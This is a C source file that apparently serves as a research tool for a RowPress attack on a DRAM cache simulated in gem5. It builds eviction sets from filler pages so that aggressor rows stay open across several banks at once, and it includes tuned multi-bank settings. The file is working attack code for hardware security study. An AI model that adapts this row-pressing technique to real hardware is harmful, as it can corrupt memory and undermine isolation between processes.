/*
 * rp_attack.c — RowPress eviction-set attack on a DRAM cache (NDC or
 * Alloy), driven by a discovered page/offset list (see rp_discover.py, R3).
 *
 * Method (mirrors mk_ref's rowpress.c, but takes its page list from
 * discovery instead of hardcoding it): keep ONE DRAM-cache row open by
 * reading its lines over and over; between reads, read "filler" lines that
 * share the aggressor lines' L1/L2 sets (so they evict the aggressor out
 * to the DRAM cache) but live in a DIFFERENT DRAM bank (so they do NOT
 * close the aggressor row). gem5's open_adaptive policy then leaves the
 * aggressor row open until refresh closes it.
 *
 *   rp_attack <npages> discover
 *       allocate the buffer, touch every page in order, print VADDRs, exit.
 *       Run under --debug-flags=MMU,RowPressMap to learn the mapping.
 *
 *   rp_attack <npages> attack <aggr_page> <off0,off1,...> <fp0,fp1,...|none>
 *             <passes>
 *       single-aggressor hammer: each pass reads the aggressor's lines (its
 *       page at the given offsets) then the same offsets of each filler page.
 *
 *   rp_attack <npages> multi <passes> [groups 1-4] [fillers 6-11] [order 0|1|2]
 *       MULTI-BANK parallel RowPress: press up to 12 aggressor rows in 12
 *       distinct banks at once (3 per bank-group, filler cluster in the
 *       group's 4th bank). This is the same construction mk_ref uses for its
 *       multi-bank attack; the page->bank mapping it assumes is the one
 *       rp_discover / RowPressMap prints (R3), and gem5 SE's contiguous frame
 *       allocation makes it deterministic. order=2 (asymmetric fillers) is
 *       the strongest no-overshoot config: `multi <passes> 3 6 2` -> 9 rows.
 *
 * The buffer layout is identical in every mode, so the page indices from a
 * discover run are valid for the matching attack run. Reads go through a
 * volatile pointer so -O2 cannot hoist the loop-invariant loads.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define PAGE   4096
#define NLINES 16
#define STRIDE 256

static int
parse_list(char *s, int *out, int max)
{
    if (!strcmp(s, "none"))
        return 0;
    int n = 0;
    for (char *t = strtok(s, ","); t && n < max; t = strtok(NULL, ","))
        out[n++] = atoi(t);
    return n;
}

/*
 * MULTI-BANK parallel RowPress (R3 mapping verified by rp_discover).
 *
 * Up to 12 aggressor rows in 12 DISTINCT banks: 3 aggressors in each of the
 * 4 bank-groups, with the group's filler cluster in its 4th bank (banks
 * 12-15). The NDC bank-group = bg0 (physical-addr bit 7, chosen by the access
 * OFFSET: 0 -> bg0=0, 128 -> bg0=1) | (bg1 = frame bit 2) << 1. Within each
 * group the 3 aggressors + the fillers share ONE L2 set (same frame mod 8 +
 * same offset), so the fillers evict the aggressors out to the NDC; each
 * aggressor bank then holds only its own row and stays open to refresh
 * (~3.9 us). All pages are multiples of 4 -> all on memory controller 3.
 *
 * The enemy is the round trip: the inner loop must return to each aggressor
 * in < 3.9 us or the row re-opens late and the open time collapses
 * ("overshoot"). Three knobs shorten the loop:
 *   groups  (1-4) : how many bank-groups to press (3 rows each).
 *   fillers (6-11): fillers per group. Floor is 6 (3 aggr + 5 fillers == the
 *                   8-way L2 set, nothing evicts). order=2 overrides this for
 *                   the congested groups.
 *   order         : 0 natural order, uniform fillers; 1 clean groups first;
 *                   2 ASYMMETRIC - clean groups (bg2/bg3, high L2 sets) get
 *                   `fillers`, congested groups (bg0/bg1, low L2 sets shared
 *                   with program data) get 10. Shortest loop that still
 *                   evicts every group -> highest open time with the most
 *                   rows. `multi <passes> 3 6 2` -> 9 rows, ~2.3 us, no
 *                   overshoot.
 */
static int
run_multi(volatile unsigned char *vbuf, char *buf, long npages,
          long passes, int groups, int fpg, int order)
{
    /* per bank-group: the 3 aggressor pages, their access offset, the filler
     * cluster's first page (+32 per filler), and the filler offset */
    static const int G_agg_page[4][3] = {{0,16,24},{4,20,28},{0,16,24},{4,20,28}};
    static const int G_agg_off[4]     = {0,0,128,128};
    static const int G_fill_base[4]   = {8,12,8,12};
    static const int G_fill_off[4]    = {0,0,128,128};
    static const int GPERM[2][4]      = {{0,1,2,3}, {1,3,0,2}};

    if (groups < 1) groups = 1;
    if (groups > 4) groups = 4;
    if (fpg < 1) fpg = 1;
    if (fpg > 11) fpg = 11;            /* filler page 12 + 32*10 = 332 */
    const int *perm = GPERM[(order == 1) ? 1 : 0];

    int AG_page[12], AG_off[12];
    int FL_page[44], FL_off[44];       /* up to 11 fillers * 4 groups */
    int NA = 0, NF = 0;
    for (int g = 0; g < groups; g++) {
        int gg = perm[g];
        int cong = (gg == 0 || gg == 2);          /* busy low-L2-set group? */
        int fc = (order == 2 && cong) ? 10 : fpg; /* asymmetric fillers */
        for (int i = 0; i < 3; i++) {
            AG_page[NA] = G_agg_page[gg][i];
            AG_off[NA]  = G_agg_off[gg];
            NA++;
        }
        for (int j = 0; j < fc; j++) {
            FL_page[NF] = G_fill_base[gg] + 32 * j;
            FL_off[NF]  = G_fill_off[gg];
            NF++;
        }
    }

    /* victim isolation: dirty ONLY the aggressor + filler pages; read-fault
     * every other page once so it stays clean and never writes back into an
     * aggressor bank during the hammer. */
    int *used = calloc(npages, sizeof(int));
    if (!used) { fprintf(stderr, "alloc failed\n"); return 1; }
    for (int a = 0; a < NA; a++) used[AG_page[a]] = 1;
    for (int f = 0; f < NF; f++) used[FL_page[f]] = 1;
    volatile uint64_t sink = 0;
    for (long pg = 0; pg < npages; pg++) {
        if (used[pg]) memset(&buf[(size_t)pg * PAGE], 0xAA, PAGE);
        else sink += vbuf[(size_t)pg * PAGE];
    }
    free(used);

    for (int a = 0; a < NA; a++)
        printf("VADDR aggr[%d] page%d off%d = %p\n", a, AG_page[a], AG_off[a],
               (void *)&buf[(size_t)AG_page[a] * PAGE + AG_off[a]]);

    for (long p = 0; p < passes; p++) {
        for (int k = 0; k < NLINES; k++) {
            for (int a = 0; a < NA; a++)          /* hammer each aggressor */
                sink += vbuf[(size_t)AG_page[a] * PAGE + AG_off[a] + k * STRIDE];
            for (int f = 0; f < NF; f++)          /* per-group eviction sets */
                sink += vbuf[(size_t)FL_page[f] * PAGE + FL_off[f] + k * STRIDE];
        }
    }
    printf("rp_attack multi passes=%ld groups=%d fillers=%d order=%d "
           "aggressors=%d sink=%llu\n", passes, groups, fpg, order, NA,
           (unsigned long long)sink);
    return 0;
}

int
main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <npages> discover | %s <npages> attack "
                "<aggr_page> <offs> <fillers|none> <passes> | %s <npages> "
                "multi <passes> [groups 1-4] [fillers 6-11] [order 0|1|2]\n",
                argv[0], argv[0], argv[0]);
        return 1;
    }
    long npages = atol(argv[1]);
    const char *mode = argv[2];

    char *buf = aligned_alloc(PAGE, (size_t)npages * PAGE);
    if (!buf) { fprintf(stderr, "alloc failed\n"); return 1; }
    volatile unsigned char *vbuf = (volatile unsigned char *)buf;

    /* multi has its own victim-isolated setup (it must NOT dirty the victim
     * rows), so handle it before the generic touch-every-page loop. */
    if (!strcmp(mode, "multi")) {
        long passes = argc > 3 ? atol(argv[3]) : 200;
        int groups  = argc > 4 ? atoi(argv[4]) : 3;
        int fillers = argc > 5 ? atoi(argv[5]) : 6;
        int order   = argc > 6 ? atoi(argv[6]) : 2;
        if (npages < 365) {
            fprintf(stderr, "multi needs npages >= 365 (got %ld)\n", npages);
            return 1;
        }
        printf("VADDR buf=%p\n", (void *)buf);
        return run_multi(vbuf, buf, npages, passes, groups, fillers, order);
    }

    /* touch every page in order so SE assigns contiguous frames (the
     * discovery and the attack then see the same layout) */
    for (long p = 0; p < npages; p++)
        buf[(size_t)p * PAGE] = (unsigned char)(p == 0 ? 0xAA : 0xBB);
    printf("VADDR buf=%p\n", (void *)buf);

    if (!strcmp(mode, "discover")) {
        printf("rp_attack discover npages=%ld\n", npages);
        return 0;
    }
    if (strcmp(mode, "attack") || argc < 7) {
        fprintf(stderr, "attack needs <aggr_page> <offs> <fillers> <passes>\n");
        return 1;
    }
    int aggr_page = atoi(argv[3]);
    int offs[64];
    int noffs = parse_list(argv[4], offs, 64);
    int fillers[64];
    int nfill = parse_list(argv[5], fillers, 64);
    long passes = atol(argv[6]);

    /* make the aggressor and filler lines dirty up front (so they are real
     * cache lines), without touching other pages during the hammer */
    for (int k = 0; k < noffs; k++)
        buf[(size_t)aggr_page * PAGE + offs[k]] = 0xAA;
    for (int f = 0; f < nfill; f++)
        for (int k = 0; k < noffs; k++)
            buf[(size_t)fillers[f] * PAGE + offs[k]] = 0xCC;

    volatile uint64_t sink = 0;
    for (long pass = 0; pass < passes; pass++) {
        for (int k = 0; k < noffs; k++) {
            /* aggressor line (keeps its row open / re-opens it) */
            sink += vbuf[(size_t)aggr_page * PAGE + offs[k]];
            /* filler lines at the same offset evict it from L1/L2 */
            for (int f = 0; f < nfill; f++)
                sink += vbuf[(size_t)fillers[f] * PAGE + offs[k]];
        }
    }
    printf("rp_attack attack aggr_page=%d offs=%d fillers=%d passes=%ld "
           "sink=%llu\n", aggr_page, noffs, nfill, passes,
           (unsigned long long)sink);
    return 0;
}
